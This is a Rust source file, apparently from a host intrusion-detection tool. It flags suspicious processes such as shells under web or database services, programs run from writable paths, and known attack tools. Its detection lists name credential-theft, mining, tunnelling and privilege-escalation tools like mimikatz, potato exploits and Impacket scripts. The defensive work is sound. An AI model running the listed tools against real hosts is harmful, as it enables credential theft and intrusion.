//! Process monitoring: what is running, who started it, and does it look
//! like an intruder (reverse shells, shells spawned by services, attack
//! tools, execution from world-writable or deleted paths, ...).

use super::extended::code::{self, Given};
use super::extended::secrets::names::reads_text;
use super::extended::{same_program, without_numbers};
use super::line::{self, Sockets};
use super::windows::commands;
use super::{memory, same_key, shells};
use crate::config::Config;
use crate::util::basename;
use std::collections::{BTreeSet, HashMap, HashSet, VecDeque};
#[cfg(target_os = "linux")]
use std::path::PathBuf;
use std::sync::Mutex;
use std::time::{Duration, Instant};
use tripvex_common::{Finding, ProcInfo, Severity};

const SHELLS: &[&str] = &[
    "sh",
    "bash",
    "dash",
    "zsh",
    "ksh",
    "csh",
    "tcsh",
    "ash",
    "fish",
    "cmd",
    "powershell",
    "pwsh",
];

/// Internet-facing services: a shell under one of these is the textbook
/// sign of remote code execution.
const WEB_SERVICES: &[&str] = &[
    "nginx", "apache2", "httpd", "php-fpm", "php-cgi", "lighttpd", "caddy", "w3wp", "tomcat",
    "uwsgi", "gunicorn", "unicorn", "puma", "haproxy",
];
/// Other daemons that rarely have a reason to start a shell.
const OTHER_SERVICES: &[&str] = &[
    "mysqld",
    "mariadbd",
    "postgres",
    "postmaster",
    "redis-server",
    "mongod",
    "memcached",
    "named",
    "vsftpd",
    "proftpd",
    "sqlservr",
    "smbd",
    "dovecot",
    "exim4",
    "elasticsearch",
];

const TOOLS_CRITICAL: &[&str] = &[
    "xmrig",
    "xmr-stak",
    "minerd",
    "cpuminer",
    "ccminer",
    "ethminer",
    "nbminer",
    "kinsing",
    "kdevtmpfsi",
    "mimikatz",
    "meterpreter",
    "cobaltstrike",
];
/// The miners and bots among those. Malware that mines kills the others it
/// finds, by name.
const RIVALS: &[&str] = &[
    "xmrig",
    "xmr-stak",
    "minerd",
    "cpuminer",
    "ccminer",
    "ethminer",
    "nbminer",
    "kinsing",
    "kdevtmpfsi",
];
const TOOLS_HIGH: &[&str] = &[
    "lazagne",
    "linpeas",
    "winpeas",
    "chisel",
    "ligolo",
    "masscan",
    "hydra",
    "sqlmap",
    "hashcat",
    "john",
    "responder",
    "bloodhound",
    "sharphound",
    "rubeus",
    "pwdump",
    "nanodump",
    "psexesvc",
    "crackmapexec",
    "nxc",
    "sliver",
    // From a service's account to SYSTEM
    "printspoofer",
    "godpotato",
    "juicypotato",
    "sweetpotato",
    "roguepotato",
    "rottenpotato",
    "badpotato",
    "efspotato",
    "sharpefspotato",
    "localpotato",
    "coercedpotato",
    "petitpotato",
    "sigmapotato",
    "deadpotato",
    "dcompotato",
    "printnotifypotato",
    "genericpotato",
    "remotepotato",
    "petitpotam",
    "adaptix",
    "neoreg",
    "impacket-",
];
/// The same, for names that other words begin with: a letter after it makes
/// it another one.
const TOOLS_HIGH_WORD: &[&str] = &["fscan"];
/// Administrators and monitoring use these as well.
const TOOLS_MEDIUM: &[&str] = &["nmap", "nuclei", "ffuf"];
/// Scripts of Impacket and the like that Python runs. The names of the first
/// mean nothing else.
const SCRIPTS_HIGH: &[&str] = &[
    "secretsdump.py",
    "wmiexec.py",
    "smbexec.py",
    "ntlmrelayx.py",
    "getuserspns.py",
    "getnpusers.py",
    "petitpotam.py",
    "neoreg.py",
];
/// Somebody's own script may be called this.
const SCRIPTS_MEDIUM: &[&str] = &[
    "psexec.py",
    "atexec.py",
    "dcomexec.py",
    "ticketer.py",
    "mssqlclient.py",
];

/// Programs in places ordinary users can write to are not system services.
fn user_writable_exe(exe: &str) -> bool {
    const PLACES: &[&str] = &[
        "/tmp/",
        "/var/tmp/",
        "/dev/shm/",
        "/home/",
        "/run/user/",
        // macOS
        "/Users/",
        "/private/tmp/",
        "/private/var/tmp/",
    ];
    let windows = || {
        let e = exe.to_ascii_lowercase();
        // ("C:" before it)
        e.get(2..)
            .is_some_and(|e| e.starts_with(r"\users\") || e.starts_with(r"\windows\temp\"))
    };
    PLACES.iter().any(|d| exe.starts_with(d)) || windows()
}

pub(super) fn norm_name(name: &str) -> String {
    let n = name.to_ascii_lowercase();
    n.strip_suffix(".exe").unwrap_or(&n).to_string()
}

pub(super) fn matches_any(name: &str, list: &[&str]) -> bool {
    list.iter()
        .any(|s| name == *s || (s.len() >= 5 && name.starts_with(s)))
}

fn called_like(name: &str, list: &[&str]) -> bool {
    list.iter().any(|s| {
        name.strip_prefix(s)
            .is_some_and(|rest| !rest.starts_with(char::is_alphabetic))
    })
}

pub(super) fn is_shell(name: &str) -> bool {
    SHELLS.contains(&name)
}

/// The program's file name, also after a package upgrade replaced the file.
pub(super) fn program_name(exe: &str) -> &str {
    basename(
        exe.trim_end_matches(" (deleted)")
            .trim_end_matches(".dpkg-tmp"),
    )
}

/// Is this a script run by a shell? Such a process is named after the script,
/// not after what it runs: `nginx-common.postinst`, which a package upgrade
/// runs, is no web server. Judged by the program the kernel says it runs; not
/// known (an empty path) is not a yes.
fn is_shell_script(p: &ProcInfo) -> bool {
    let program = norm_name(program_name(&p.exe));
    if program == "busybox" {
        // One program for everything, its own web server included.
        let argv0 = p.cmdline.split_whitespace().next().unwrap_or("");
        return is_shell(&norm_name(basename(argv0)));
    }
    is_shell(&program)
}

/// Programs that say only in their arguments what they are.
pub(super) fn is_java(name: &str) -> bool {
    matches!(name, "java" | "jsvc")
}

/// Java web servers run as `java` (or Commons Daemon's `jsvc`), so the
/// "tomcat" entry in `WEB_SERVICES` only matches on Windows (Tomcat9.exe).
/// Recognise Tomcat on Unix by its main class.
fn is_java_web_server(name: &str, cmdline: &str) -> bool {
    is_java(name) && cmdline.to_ascii_lowercase().contains("org.apache.catalina")
}

/// A network service, by the file it runs, which it cannot make up.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub(super) fn network_service(p: &ProcInfo) -> bool {
    let n = norm_name(program_name(&p.exe));
    matches_any(&n, WEB_SERVICES)
        || matches_any(&n, OTHER_SERVICES)
        || is_java_web_server(&n, &p.cmdline)
}

/// Programs that run any code they are given, whatever name that then takes.
fn runs_any_code(program: &str) -> bool {
    const EXACT: &[&str] = &[
        "node", "nodejs", "deno", "bun", "java", "jsvc", "busybox", "toybox", "tclsh", "guile",
        "gdb", "awk", "gawk", "mawk",
    ];
    const VERSIONED: &[&str] = &[
        "python", "pypy", "perl", "ruby", "jruby", "lua", "ld-", "tclsh", "guile", "qemu-",
        "php-cgi",
    ];
    EXACT.contains(&program)
        || VERSIONED.iter().any(|v| program.starts_with(v))
        // php, php8.3; not php-fpm, which is a service.
        || program.strip_prefix("php").is_some_and(|v| {
            v.bytes().all(|b| b.is_ascii_digit() || b == b'.')
        })
}

/// Is `program` what this service is written for? Most are programs of their
/// own; some run in an interpreter, and have only their name to go by.
fn runs_in(service: &str, program: &str) -> bool {
    let any = |of: &[&str]| of.iter().any(|p| program.starts_with(p));
    match service {
        s if s.starts_with("gunicorn") || s.starts_with("uwsgi") => any(&["python", "pypy"]),
        s if s.starts_with("unicorn") || s.starts_with("puma") => {
            any(&["ruby", "jruby", "truffleruby", "java"])
        }
        s if s.starts_with("tomcat") || s == "java" || s == "jsvc" => any(&["java", "jsvc"]),
        s if s.starts_with("httpd") => any(&["busybox", "toybox"]),
        s if s.starts_with("php-cgi") => any(&["php-cgi"]),
        // One program under two names, in Debian.
        "redis-server" => any(&["redis", "valkey"]),
        s => program == s,
    }
}

/// Is a program or process of this name a network service, and is it of the
/// web tier?
fn known_service(name: &str, cmdline: &str) -> Option<bool> {
    let web = matches_any(name, WEB_SERVICES) || is_java_web_server(name, cmdline);
    (web || matches_any(name, OTHER_SERVICES)).then_some(web)
}

/// The names by which `allow.service_shells` can know this service: that of
/// its process and that of its program. The first is the one to suggest: the
/// program's where the process has a name of its own. (Samba 4.22 calls the
/// process of each client `smbd[192.0.2.10]`.)
pub(super) fn listed_as(a: &ProcInfo) -> Vec<String> {
    let name = norm_name(&a.name);
    let program = norm_name(program_name(&a.exe));
    if unnamed_node(&name, &program) {
        return vec![program, name];
    }
    let its_own = !program.is_empty() && !runs_any_code(&program) && !is_shell(&program);
    if !its_own || program == name {
        vec![name]
    } else if known_service(&program, "").is_none() || known_service(&name, &a.cmdline).is_some() {
        vec![name, program]
    } else {
        vec![program, name]
    }
}

/// Node.js calls itself this from version 24 on, until the application gives
/// it a title.
fn unnamed_node(name: &str, program: &str) -> bool {
    matches!(name, "mainthread" | "node-mainthread") && matches!(program, "node" | "nodejs")
}

/// Did the administrator name this one (`detect.service_names`), by its
/// process or its program? One that runs any code is not what it runs: `npm`
/// is node too, and its work is to start shells.
fn named_by_config(name: &str, program: &str, cfg: &Config) -> bool {
    let by_program = !program.is_empty() && !runs_any_code(program) || unnamed_node(name, program);
    let mut names = cfg.detect.service_names.iter().map(|s| norm_name(s));
    names.any(|s| s == name || by_program && s == program)
}

/// Those running that `detect.service_names` covers by their program alone,
/// for the log. (Until 0.8.0 it went by the process name.)
pub fn named_by_program(procs: &[ProcInfo], cfg: &Config) -> Vec<String> {
    if cfg.detect.service_names.is_empty() {
        return Vec::new();
    }
    let newly = |p: &&ProcInfo| {
        let (name, program) = (norm_name(&p.name), norm_name(program_name(&p.exe)));
        named_by_config(&name, &program, cfg) && !named_by_config(&name, "", cfg)
    };
    // (Whoever started it chose both.)
    let plain = |s: &str| crate::state::plain(s, 100);
    let say = |p: &ProcInfo| format!("{} (pid {}, {})", plain(&p.name), p.pid, plain(&p.exe));
    procs.iter().filter(newly).map(say).collect()
}

/// Who started a service: the system, or somebody with an account here?
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum StartedBy {
    /// Not looked at.
    #[default]
    NotAsked,
    System,
    Person,
    /// What runs jobs, terminals or mail filters for people did.
    #[cfg_attr(not(target_os = "linux"), allow(dead_code))]
    ForPeople,
    Unsure,
}

struct Service {
    /// Of the web tier, or one the administrator named.
    web: bool,
    /// Why this may not be the service it seems to be. Anybody with an account
    /// can start a program and choose its name: that must not be enough to
    /// have the host cut off.
    doubt: Option<String>,
}

/// Is this process a network service?
fn service(a: &ProcInfo, by: StartedBy, cfg: &Config) -> Option<Service> {
    let name = norm_name(&a.name);
    let program = norm_name(program_name(&a.exe));
    let extra = named_by_config(&name, &program, cfg);
    // Anyone can name a program of their own "nginx", and package scripts are
    // named after the service they belong to. (Whatever started the script is
    // still looked at.)
    if !extra && (user_writable_exe(&a.exe) || is_shell_script(a)) {
        return None;
    }
    let mut doubt = None;
    let web = if extra {
        true
    } else if let Some(web) = known_service(&program, "").filter(|_| !runs_any_code(&program)) {
        // Whatever it calls itself: that is for each process to choose.
        web
    } else {
        let web = known_service(&name, &a.cmdline)?;
        if program.is_empty() {
            doubt =
                Some("Which program it runs could not be read, and a name proves nothing".into());
        } else if !runs_in(&name, &program) {
            if by == StartedBy::Person {
                return None;
            }
            doubt = Some(format!(
                "Only its name is that of a service: the program it runs is '{}'",
                program
            ));
        }
        web
    };
    let doubt = doubt.or_else(|| match by {
        StartedBy::System => None,
        StartedBy::Person => Some("Somebody with an account on this host started it, not the system".into()),
        StartedBy::ForPeople => Some("It runs under a systemd unit that Tripvex knows for running what people with an account tell it to: jobs, terminals, builds or mail filters (`systemctl status` with its process id names the unit)".into()),
        StartedBy::NotAsked | StartedBy::Unsure => Some("Nothing shows that the system started it, and not somebody with an account on this host".into()),
    });
    Some(Service { web, doubt })
}

/// Is this process a network service, whoever started it? `Some(true)`: of the
/// web tier, or one the administrator named. For rules that never contain.
pub(super) fn is_service(a: &ProcInfo, cfg: &Config) -> Option<bool> {
    service(a, StartedBy::NotAsked, cfg).map(|s| s.web)
}

/// Who started the service this process belongs to. Its first process is
/// asked: php-fpm runs the site of each user under that user's account.
#[cfg(target_os = "linux")]
fn started_by(a: &ProcInfo) -> StartedBy {
    use crate::detect::accounts;
    let read = |pid: u32, f: &str| crate::util::read_lossy(format!("/proc/{}/{}", pid, f));
    let stat = |pid: u32| read(pid, "stat").and_then(|s| parse_stat(&s));
    let exe = |pid: u32| {
        let link = std::fs::read_link(format!("/proc/{}/exe", pid)).unwrap_or_default();
        link.to_string_lossy().into_owned()
    };
    let (mut pid, mut start, mut up) = (a.pid, a.start, a.ppid);
    for _ in 0..8 {
        let Some((name, above, started)) = stat(up).filter(|_| up != 0) else {
            break;
        };
        if !same_service(a, &name, &exe(up)) {
            break;
        }
        (pid, start, up) = (up, started, above);
    }
    let uids = accounts::uids(&read(pid, "status").unwrap_or_default());
    let terminal = |pid: u32| read(pid, "stat").is_some_and(|s| has_terminal(&s));
    let led = || {
        // A service has none; what people start in one usually does.
        if terminal(pid) {
            return false;
        }
        let mut up = up;
        for _ in 0..16 {
            if up <= 1 {
                return true;
            }
            let Some((name, above, _)) = stat(up) else {
                return false;
            };
            let own = accounts::uids(&read(up, "status").unwrap_or_default());
            let same = own.first() == uids.first();
            if (same && terminal(up)) || (!same && !starts_services(&name, &exe(up))) {
                return false;
            }
            up = above;
        }
        false
    };
    let by = who_started(
        &uids,
        accounts::first_uid(),
        read(pid, "loginuid").and_then(|l| l.trim().parse().ok()),
        &read(pid, "cgroup").unwrap_or_default(),
        led,
    );
    // Meanwhile its id may have gone to another process, or the process gone
    // on to run another program, one that takes an account of the system.
    match stat(pid) {
        Some((_, _, s)) if s == start && same_file(&a.exe, &exe(pid)) => by,
        _ => StartedBy::Unsure,
    }
}

/// Where something that the system started lives, as only root can say.
#[derive(Clone, Debug, PartialEq, Eq)]
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub(super) enum Home {
    /// A systemd unit. In a guest its name has that of the guest in front.
    Unit(String),
    /// A container for one application, by its id.
    Container(String),
    /// A guest system (LXC, systemd-nspawn) or, without a name, this host:
    /// what is in it belongs to no unit.
    System(String),
}

/// Where this service lives, if the system started it and it is there for
/// nobody in particular.
#[cfg(target_os = "linux")]
pub(super) fn system_service(a: &ProcInfo) -> Option<Home> {
    if started_by(a) != StartedBy::System {
        return None;
    }
    // (All of root's counts as the system's there, also what root started at
    // a prompt.)
    let read = |f: &str| crate::util::read_lossy(format!("/proc/{}/{}", a.pid, f));
    let home = home_of(&read("cgroup").unwrap_or_default())?;
    let login = read("loginuid").and_then(|l| l.trim().parse::<u32>().ok());
    let stat = read("stat")?;
    let same = parse_stat(&stat).is_some_and(|(_, _, start)| start == a.start);
    // (Containers can have a terminal nobody sits at, and only root starts one.)
    let own = matches!(home, Home::Container(_));
    let by_hand = login.is_some_and(|l| l != u32::MAX) || has_terminal(&stat);
    (same && (own || !by_hand)).then_some(home)
}

#[cfg(not(target_os = "linux"))]
pub(super) fn system_service(_a: &ProcInfo) -> Option<Home> {
    None
}

/// The same going by its control groups, as in /proc/<pid>/cgroup.
#[cfg(any(target_os = "linux", test))]
fn home_of(cgroup: &str) -> Option<Home> {
    let paths = || {
        let path = cgroup.lines().filter_map(|l| l.splitn(3, ':').nth(2));
        path.map(|p| p.split('/').filter(|c| !c.is_empty()).collect::<Vec<_>>())
    };
    let any = |is: &dyn Fn(&str) -> bool| paths().any(|p| p.iter().any(|c| is(c)));
    if any(&|c| c == "user.slice") {
        // (`su app` in an init script.)
        return any(&|c| c.starts_with("session-c")).then(|| Home::System(String::new()));
    }
    if any(&|c| runs_for_people(c) || manages_the_host(c)) {
        return None;
    }
    let clip = |s: String| crate::util::clip(&s, 160);
    let id = |c: &&str| {
        let hex = |w: &&str| w.len() == 64 && w.bytes().all(|b| b.is_ascii_hexdigit());
        c.split(['-', '.']).find(hex).map(str::to_string)
    };
    if let Some(id) = paths().find_map(|p| p.iter().find_map(id)) {
        return Some(Home::Container(id));
    }
    let unit = |p: &[&str]| {
        p.iter()
            .rfind(|c| c.ends_with(".service"))
            .map(|u| u.to_string())
    };
    for p in paths() {
        let Some(i) = p.iter().position(|c| is_container(c)) else {
            continue;
        };
        // (/lxc/101/ns/system.slice/x.service, /lxc.payload.web/...)
        let bare = ["lxc", "lxc.payload", "lxc.monitor", "machine.slice"].contains(&p[i]);
        let end = (i + 1 + usize::from(bare)).min(p.len());
        let guest = p[i..end].join("/");
        return Some(match unit(&p[end..]) {
            Some(u) => Home::Unit(clip(format!("{}/{}", guest, u))),
            None => Home::System(clip(guest)),
        });
    }
    let unit = paths().find_map(|p| unit(&p));
    Some(unit.map_or(Home::System(String::new()), |u| Home::Unit(clip(u))))
}

/// `ps` tells the account, and nothing about how the process came about.
#[cfg(target_os = "macos")]
fn started_by(a: &ProcInfo) -> StartedBy {
    match a.user.as_str() {
        "root" | "daemon" | "nobody" => StartedBy::System,
        u if u.starts_with('_') => StartedBy::System,
        _ => StartedBy::Unsure,
    }
}

/// Services run in session 0, and what people start on their desktop does not.
/// But a login over SSH or WinRM is in session 0 as well.
#[cfg(windows)]
fn started_by(a: &ProcInfo) -> StartedBy {
    let mut session = 0;
    // SAFETY: a plain call; the result goes to a local variable.
    let known = unsafe {
        windows_sys::Win32::System::RemoteDesktop::ProcessIdToSessionId(a.pid, &mut session)
    };
    if known == 0 {
        return StartedBy::Unsure;
    }
    if session != 0 {
        return StartedBy::Person;
    }
    // IIS runs a site under the account the administrator chose for it.
    let iis = a
        .exe
        .to_ascii_lowercase()
        .ends_with(r"\windows\system32\inetsrv\w3wp.exe");
    if iis || account_of(a.pid).is_some_and(|sid| of_the_system(&sid)) {
        return StartedBy::System;
    }
    // So can a service have an account of its own: look for what starts it.
    let all: HashMap<u32, ProcInfo> = list().into_iter().map(|p| (p.pid, p)).collect();
    let mut up = a.ppid;
    for _ in 0..8 {
        match all.get(&up) {
            Some(p) if !a.exe.is_empty() && p.exe == a.exe && p.pid != p.ppid => up = p.ppid,
            Some(p)
                if norm_name(&p.name) == "services"
                    && account_of(p.pid).is_some_and(|sid| of_the_system(&sid)) =>
            {
                return StartedBy::System;
            }
            _ => break,
        }
    }
    StartedBy::Unsure
}

/// What Windows says about the rights a process runs with. `size`: the bytes
/// of the answer. Where it always has the same number, Windows wants to be
/// given just that number, and answers nothing where there is room for more.
/// `read` gets what it answered.
#[cfg(windows)]
fn token<T>(
    pid: u32,
    class: windows_sys::Win32::Security::TOKEN_INFORMATION_CLASS,
    size: usize,
    read: impl FnOnce(&[u64; 32]) -> T,
) -> Option<T> {
    use windows_sys::Win32::Foundation::CloseHandle;
    use windows_sys::Win32::Security::{GetTokenInformation, TOKEN_QUERY};
    use windows_sys::Win32::System::Threading::{
        OpenProcess, OpenProcessToken, PROCESS_QUERY_LIMITED_INFORMATION,
    };
    // Larger than the largest answer asked for here: a TOKEN_USER with its SID
    // (68 bytes at most).
    let mut buf = [0u64; 32];
    let size = size.min(std::mem::size_of_val(&buf)) as u32;
    let mut ok = 0;
    // SAFETY: plain Win32 calls. The buffer is no smaller than what it is given
    // with, and the handles are closed.
    unsafe {
        let process = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, pid);
        if process.is_null() {
            return None;
        }
        let mut token = std::ptr::null_mut();
        if OpenProcessToken(process, TOKEN_QUERY, &mut token) != 0 {
            let mut n = 0;
            ok = GetTokenInformation(token, class, buf.as_mut_ptr().cast(), size, &mut n);
            CloseHandle(token);
        }
        CloseHandle(process);
    }
    (ok != 0).then(|| read(&buf))
}

/// The account a process runs under, as Windows writes it in memory (a SID).
#[cfg(windows)]
fn account_of(pid: u32) -> Option<Vec<u8>> {
    use windows_sys::Win32::Security::{GetLengthSid, TokenUser, TOKEN_USER};
    token(pid, TokenUser, usize::MAX, |buf| {
        // SAFETY: Windows filled in a TOKEN_USER, for which the buffer is
        // aligned, and its SID lies in the same buffer.
        unsafe {
            let user = (*buf.as_ptr().cast::<TOKEN_USER>()).User.Sid;
            let len = GetLengthSid(user) as usize;
            std::slice::from_raw_parts(user.cast::<u8>(), len).to_vec()
        }
    })
}

/// Does it run with the rights of an administrator, switched on?
#[cfg(windows)]
pub(super) fn elevated(pid: u32) -> Option<bool> {
    use windows_sys::Win32::Security::{TokenElevation, TOKEN_ELEVATION};
    // (One number of 32 bits.)
    let size = std::mem::size_of::<TOKEN_ELEVATION>();
    token(pid, TokenElevation, size, |buf| buf[0] as u32 != 0)
}

#[cfg(not(windows))]
pub(super) fn elevated(_pid: u32) -> Option<bool> {
    None
}

/// Did the system start this service, and not somebody with an account here?
pub(super) fn system_started(service: &ProcInfo) -> bool {
    started_by(service) == StartedBy::System
}

/// SYSTEM, LOCAL SERVICE and NETWORK SERVICE (S-1-5-18 to 20), and those that
/// Windows makes up for a service (S-1-5-80-...) or an IIS site (82).
#[cfg(any(windows, test))]
fn of_the_system(sid: &[u8]) -> bool {
    // Revision, number of parts, authority (6 bytes), parts of 4 bytes each.
    let (Some([1, parts, 0, 0, 0, 0, 0, 5]), Some(first)) = (sid.get(..8), sid.get(8..12)) else {
        return false;
    };
    match u32::from_le_bytes([first[0], first[1], first[2], first[3]]) {
        18..=20 => *parts == 1,
        80 | 82 => *parts > 1,
        _ => false,
    }
}

#[cfg(not(any(target_os = "linux", target_os = "macos", windows)))]
fn started_by(_: &ProcInfo) -> StartedBy {
    StartedBy::NotAsked
}

/// Ask about those that seem to be services. Most processes have none above
/// them, and cost nothing here.
fn services_started_by<'a>(
    ancestors: impl Iterator<Item = &'a ProcInfo>,
    cfg: &Config,
    ask: impl Fn(&ProcInfo) -> StartedBy,
) -> Vec<StartedBy> {
    ancestors
        .map(|a| match service(a, StartedBy::NotAsked, cfg) {
            Some(_) => ask(a),
            None => StartedBy::NotAsked,
        })
        .collect()
}

/// The same program, also when an upgrade replaces its file meanwhile?
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub(super) fn same_file(a: &str, b: &str) -> bool {
    fn path(e: &str) -> &str {
        e.trim_end_matches(" (deleted)")
            .trim_end_matches(".dpkg-tmp")
    }
    !a.is_empty() && path(a) == path(b)
}

/// Is a process with this name and program part of the same service as `a`?
#[cfg(any(target_os = "linux", test))]
fn same_service(a: &ProcInfo, name: &str, exe: &str) -> bool {
    let (own, name) = (norm_name(&a.name), norm_name(name));
    let one_of = |list: &[&str]| {
        list.iter()
            .any(|s| own.starts_with(s) && name.starts_with(s))
    };
    same_file(&a.exe, exe)
        && (!runs_any_code(&norm_name(program_name(exe)))
            || own == name
            || one_of(WEB_SERVICES)
            || one_of(OTHER_SERVICES))
}

/// Does this program, which runs under another account than the service below
/// it, start services? Others that change to an account run what somebody
/// with that account tells them to: a mail server a filter, for example.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub(super) fn starts_services(name: &str, exe: &str) -> bool {
    const EXACT: &[&str] = &[
        "init",
        "systemd",
        "upstart",
        "su",
        "sudo",
        "doas",
        "runuser",
        "setpriv",
        "gosu",
        "su-exec",
        "tini",
        "dumb-init",
        "docker-init",
        "supervise",
        "svscan",
        "setuidgid",
        "chpst",
        "monit",
        "god",
        "openrc",
        "conmon",
    ];
    const VERSIONED: &[&str] = &[
        "supervis",
        "circus",
        "runsv",
        "s6-",
        "start-stop-daemon",
        "daemonize",
        "pm2",
        "passenger",
        "containerd-shim",
    ];
    let (name, program) = (norm_name(name), norm_name(program_name(exe)));
    is_shell(&program)
        || [&name, &program].into_iter().any(|n| {
            matches_any(n, WEB_SERVICES)
                || EXACT.contains(&n.as_str())
                || VERSIONED.iter().any(|v| n.starts_with(v))
        })
}

/// systemd units that run what people with an account tell them to. `*`:
/// whatever follows. (An application may well be called `courier-api`.)
#[cfg(any(target_os = "linux", test))]
fn runs_for_people(unit: &str) -> bool {
    const UNITS: &[&str] = &[
        // Logins, terminals and desktops
        "ssh",
        "sshd",
        "sshd-*",
        "dropbear*",
        "getty",
        "serial-getty",
        "console-getty",
        "container-getty",
        "tailscaled",
        "teleport",
        "amazon-ssm*",
        "snap.amazon-ssm*",
        "cockpit",
        "cockpit-session*",
        "cockpit-ws*",
        "webmin*",
        "usermin*",
        "ttyd*",
        "wetty*",
        "gotty*",
        "shellinabox*",
        "code-server*",
        "openvscode-server*",
        "code-tunnel*",
        "coder",
        "coder-agent*",
        "rstudio*",
        "jupyter*",
        "xrdp*",
        "vnc*",
        "x11vnc*",
        "x0vncserver*",
        "tigervnc*",
        "tightvnc*",
        "turbovnc*",
        "kasmvnc*",
        "novnc*",
        "xpra*",
        "nxserver*",
        "x2go*",
        // Jobs
        "cron",
        "crond",
        "cron-*",
        "cronie*",
        "anacron*",
        "fcron*",
        "incron*",
        "atd",
        "slurm*",
        "pbs",
        "pbs_*",
        "torque*",
        "condor",
        "condor_*",
        "htcondor*",
        "sge_*",
        "sgeexecd*",
        "gridengine*",
        "lsf",
        "lsfd",
        "nomad",
        "rundeck*",
        // Builds
        "jenkins*",
        "gitlab-runner*",
        "actions.runner*",
        "actions-runner*",
        "github-runner*",
        "act_runner*",
        "act-runner*",
        "gitea-runner*",
        "gitea-act*",
        "forgejo-runner*",
        "buildkite*",
        "buildbot*",
        "vsts.agent*",
        "vsts-agent*",
        "drone-runner*",
        "drone-agent*",
        "woodpecker-agent*",
        "teamcity-agent*",
        "teamcityagent*",
        "bamboo-agent*",
        "concourse-worker*",
        "circleci*",
        "go-agent*",
        // Mail: a filter in ~/.forward
        "postfix",
        "exim",
        "exim4",
        "sendmail",
        "opensmtpd",
        "smtpd",
        "dovecot*",
        "courier",
        "courier-auth*",
        "courier-imap*",
        "courier-mta*",
        "courier-msa*",
        "courier-pop*",
        "courier-filter*",
        "fetchmail",
        "qmail*",
    ];
    let Some(name) = unit.strip_suffix(".service") else {
        return false;
    };
    let name = name.split('@').next().unwrap_or(name);
    UNITS.iter().any(|u| match u.strip_suffix('*') {
        Some(start) => name.starts_with(start),
        None => name == *u,
    })
}

/// systemd units that manage this host or watch over it: starting programs is
/// their work. `*`: whatever follows.
#[cfg(any(target_os = "linux", test))]
fn manages_the_host(unit: &str) -> bool {
    const UNITS: &[&str] = &[
        "pve*",
        "pmg*",
        "proxmox-*",
        "spiceproxy*",
        "salt-*",
        "puppet*",
        "pcsd*",
        "k3s*",
        "rke2*",
        "kubelet*",
        "munin-node*",
        "check-mk-agent*",
        "nrpe*",
        "nagios*",
        "icinga*",
        "zabbix*",
        "netdata*",
        "splunk*",
        "datadog-agent*",
        "wazuh*",
    ];
    let Some(name) = unit.strip_suffix(".service") else {
        return false;
    };
    let name = name.to_ascii_lowercase();
    UNITS.iter().any(|u| match u.strip_suffix('*') {
        Some(start) => name.starts_with(start),
        None => name == *u,
    })
}

#[cfg(any(target_os = "linux", test))]
fn is_cron(unit: &str) -> bool {
    let known = ["cron", "crond", "cronie", "anacron", "fcron"];
    unit.strip_suffix(".service")
        .is_some_and(|name| known.contains(&name))
}

/// Is this part of a control group's path a container that root started?
#[cfg(any(target_os = "linux", test))]
fn is_container(part: &str) -> bool {
    const OF: &[&str] = &[
        "docker",
        "kubepods",
        "lxc",
        "machine.slice",
        "libpod",
        "nerdctl",
        "cri-",
        "ecs",
    ];
    // containerd's own have nothing but their id.
    let id = part.len() == 64 && part.bytes().all(|b| b.is_ascii_hexdigit());
    id || (!part.ends_with(".service") && OF.iter().any(|c| part.starts_with(c)))
}

/// `uids`: its accounts (real, effective, saved, for files). `login`: the
/// account that logged in, for all that comes of a login. Nobody can change
/// it then; what the system started has none, and can still give itself one.
/// `cgroup`: as in /proc/<pid>/cgroup; only root can move a process out of
/// what systemd put it in. `led`: whether nothing but what starts services is
/// above it, and no terminal.
#[cfg(any(target_os = "linux", test))]
fn who_started(
    uids: &[u32],
    first_account: u32,
    login: Option<u32>,
    cgroup: &str,
    led: impl FnOnce() -> bool,
) -> StartedBy {
    const NOBODY: [u32; 2] = [65534, u32::MAX - 1];
    const NO_LOGIN: u32 = u32::MAX;
    let Some(&uid) = uids.first() else {
        return StartedBy::Unsure;
    };
    // systemd makes up accounts for services from 61184 on (DynamicUser).
    let of_the_system =
        |u: &u32| *u < first_account || (61184..=65519).contains(u) || NOBODY.contains(u);
    let only_the_system = uids.iter().all(of_the_system);
    if uid == 0 && only_the_system {
        return StartedBy::System;
    }
    let parts = || {
        cgroup
            .lines()
            .filter_map(|l| l.splitn(3, ':').nth(2))
            .flat_map(|path| path.split('/'))
    };
    let session = parts().any(|p| p == "user.slice");
    let for_people = parts().any(runs_for_people);
    let container = !session && parts().any(is_container);
    let unit = !session && !for_people && parts().any(|p| p.ends_with(".service"));
    let login = login.filter(|l| *l != NO_LOGIN);
    // Whatever its number: people from an older system keep theirs, and a
    // directory may give out any. (No login leads to a container of root's,
    // nor to an account of the system in a unit.)
    if uid != 0 && login == Some(uid) && !container && !(unit && only_the_system) {
        return StartedBy::Person;
    }
    if for_people && !session {
        // (`sudo -u www-data` in a job of root's own: cron gives each job the
        // login of the account whose it is.)
        let of_root = login == Some(0) && parts().any(is_cron);
        return if only_the_system && of_root {
            StartedBy::System
        } else {
            StartedBy::ForPeople
        };
    }
    if only_the_system {
        // `sudo -u www-data`, by somebody who may do no more than that.
        // Without a login id, the slice says whose session it is.
        let slice = || {
            let uid = |p: &str| {
                p.strip_prefix("user-")?
                    .strip_suffix(".slice")?
                    .parse()
                    .ok()
            };
            parts().find_map(uid)
        };
        let person = match login {
            Some(l) => l != 0,
            None => slice().is_some_and(|l: u32| !of_the_system(&l)),
        };
        return if session && person {
            StartedBy::Unsure
        } else {
            StartedBy::System
        };
    }
    if of_the_system(&uid) {
        // A setuid program that somebody started, `at` for example.
        return StartedBy::Unsure;
    }
    // An application often has an ordinary account of its own.
    if session {
        // `su app` in a unit or an init script opens a session as well, and
        // systemd numbers one without a login differently: "session-c1".
        return match login {
            None if parts().any(|p| p.starts_with("session-c")) => StartedBy::Unsure,
            Some(l) if l != uid => StartedBy::Unsure,
            _ => StartedBy::Person,
        };
    }
    if container {
        // Only root can start one here, also `sudo podman run` after a login.
        return StartedBy::System;
    }
    if login.is_some() || !unit || !led() {
        return StartedBy::Unsure;
    }
    StartedBy::System
}

/// What a shell or an interpreter runs, going by its arguments.
